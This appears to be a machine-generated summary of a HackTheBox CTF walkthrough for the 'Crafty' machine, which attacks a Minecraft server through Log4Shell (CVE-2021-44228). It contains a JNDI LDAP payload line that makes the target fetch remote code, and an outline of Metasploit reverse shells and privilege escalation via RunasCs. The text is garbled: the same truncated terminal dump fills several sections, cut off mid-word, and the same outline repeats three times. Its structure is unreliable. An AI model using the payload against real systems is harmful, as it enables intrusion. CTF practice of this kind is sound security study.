# Crafty

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-87B3EE842A106A2F`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/unclasified/Crafty/index.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/unclasified/Crafty/index.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** easy

## Description

PORT STATE SERVICE VERSION 80/tcp open http Microsoft IIS httpd 10.0 25565/tcp open minecraft Minecraft 1.16.5 (Protocol: 127, Message: Crafty Server, Users: 0/100) └─$ python3 start.py Enter your username: user123 Enter your password (leave blank for offline mode): Enter server host or host:port (enclose IPv6 addresses in square brackets): {target_ip} Connecting in offline mode... Connected. └─$ python3 poc.py --userip {target_ip} --webport 80 --lport 9999 [!] CVE: CVE-2021-44228 [!] Github repo: https://github.com/kozmer/log4j-shell-poc [+] Exploit java class created success [+] Setting up LDAP server [+] Send me: ${jndi:ldap://{target_ip}:1389/a} [+] Starting Webserver on port 80 http://0.

## Concept

PORT STATE SERVICE VERSION 80/tcp open http Microsoft IIS httpd 10.0 25565/tcp open minecraft Minecraft 1.16.5 (Protocol: 127, Message: Crafty Server, Users: 0/100) └─$ python3 start.py Enter your username: user123 Enter your password (leave blank for offline mode): Enter server host or host:port (enclose IPv6 addresses in square brackets): {target_ip} Connecting in offline mode... Connected. └─$ python3 poc.py --userip {target_ip} --webport 80 --lport 9999 [!] CVE: CVE-2021-44228 [!] Github repo: https://github.com/kozmer/log4j-shell-poc [+] Exploit java class created success [+] Setting up LDAP server [+] Send me: ${jndi:ldap://{target_ip}:1389/a} [+] Starting Webserver on port 80 http://0.

## Objective

Reproduce the documented solution for Crafty and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- nmap 信息搜集
- nmap 信息搜集 (command 2)
- nmap 信息搜集 (command 3)

## Tools

nmap, netcat, python, file, jadx

## Phases

### analysis: nmap 信息搜集

PORT STATE SERVICE VERSION 80/tcp open http Microsoft IIS httpd 10.0 25565/tcp open minecraft Minecraft 1.16.5 (Protocol: 127, Message: Crafty Server, Users: 0/100) └─$ python3 start.py Enter your username: user123 Enter your password (leave blank for offline mode): Enter server host or host:port (enclose IPv6 addresses in square brackets): {target_ip} Connecting in offline mode... Connected. └─$ python3 poc.py --userip {target_ip} --webport 80 --lport 9999 [!] CVE: CVE-2021-44228 [!] Github rep

Documented artifact:
## 基于 Minecraft 进行 Log4j 攻击

### 连接服务器

使用 [ammaraskar/pyCraft - Github](https://github.com/ammaraskar/pyCraft) 与服务器进行连接

**Expected:** ### 构建 Log4j 攻击载荷

使用 [kozmer/log4j-shell-poc - Github](https://github.com/kozmer/log4j-shell-poc)
...
### 发送 Log4j 载荷
...
在 Log4j 载荷服务器中得到
...
在监听器中得到
...
## User - crafty\svc_minecraft

### flag - user
...
### 反弹至 Metasploit

生成载荷
...
开启 http 投递载荷
...
下载载荷
...
启动监听器
...
执行载荷
...
收到回连的 shell
...
## Minecraft 插件探测

在 Minecraft 插件目录中发现
...
将这个文件下载下来
...
### 提权至 administrator

生成一个新的 meterpreter 载荷
...
借助 [antonioCoco/RunasCs - Github](https://github.com/antonioCoco/RunasCs) 这个项目

上传文件
...
启动监听器
...
以 administrator 执行载荷
...
收到回连
...
## User - Administrator

### flag - root

### analysis: nmap 信息搜集 (command 2)

PORT STATE SERVICE VERSION 80/tcp open http Microsoft IIS httpd 10.0 25565/tcp open minecraft Minecraft 1.16.5 (Protocol: 127, Message: Crafty Server, Users: 0/100) └─$ python3 start.py Enter your username: user123 Enter your password (leave blank for offline mode): Enter server host or host:port (enclose IPv6 addresses in square brackets): {target_ip} Connecting in offline mode... Connected. └─$ python3 poc.py --userip {target_ip} --webport 80 --lport 9999 [!] CVE: CVE-2021-44228 [!] Github rep

Documented artifact:
### 插件逆向分析

使用 Jadx 进行分析

在其中发现一个密码

**Expected:** ### 构建 Log4j 攻击载荷

使用 [kozmer/log4j-shell-poc - Github](https://github.com/kozmer/log4j-shell-poc)
...
### 发送 Log4j 载荷
...
在 Log4j 载荷服务器中得到
...
在监听器中得到
...
## User - crafty\svc_minecraft

### flag - user
...
### 反弹至 Metasploit

生成载荷
...
开启 http 投递载荷
...
下载载荷
...
启动监听器
...
执行载荷
...
收到回连的 shell
...
## Minecraft 插件探测

在 Minecraft 插件目录中发现
...
将这个文件下载下来
...
### 提权至 administrator

生成一个新的 meterpreter 载荷
...
借助 [antonioCoco/RunasCs - Github](https://github.com/antonioCoco/RunasCs) 这个项目

上传文件
...
启动监听器
...
以 administrator 执行载荷
...
收到回连
...
## User - Administrator

### flag - root

### analysis: nmap 信息搜集 (command 3)

PORT STATE SERVICE VERSION 80/tcp open http Microsoft IIS httpd 10.0 25565/tcp open minecraft Minecraft 1.16.5 (Protocol: 127, Message: Crafty Server, Users: 0/100) └─$ python3 start.py Enter your username: user123 Enter your password (leave blank for offline mode): Enter server host or host:port (enclose IPv6 addresses in square brackets): {target_ip} Connecting in offline mode... Connected. └─$ python3 poc.py --userip {target_ip} --webport 80 --lport 9999 [!] CVE: CVE-2021-44228 [!] Github rep

**Expected:** ### 构建 Log4j 攻击载荷

使用 [kozmer/log4j-shell-poc - Github](https://github.com/kozmer/log4j-shell-poc)
...
### 发送 Log4j 载荷
...
在 Log4j 载荷服务器中得到
...
在监听器中得到
...
## User - crafty\svc_minecraft

### flag - user
...
### 反弹至 Metasploit

生成载荷
...
开启 http 投递载荷
...
下载载荷
...
启动监听器
...
执行载荷
...
收到回连的 shell
...
## Minecraft 插件探测

在 Minecraft 插件目录中发现
...
将这个文件下载下来
...
### 提权至 administrator

生成一个新的 meterpreter 载荷
...
借助 [antonioCoco/RunasCs - Github](https://github.com/antonioCoco/RunasCs) 这个项目

上传文件
...
启动监听器
...
以 administrator 执行载荷
...
收到回连
...
## User - Administrator

### flag - root

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/unclasified/Crafty/index.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/unclasified/Crafty/index.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
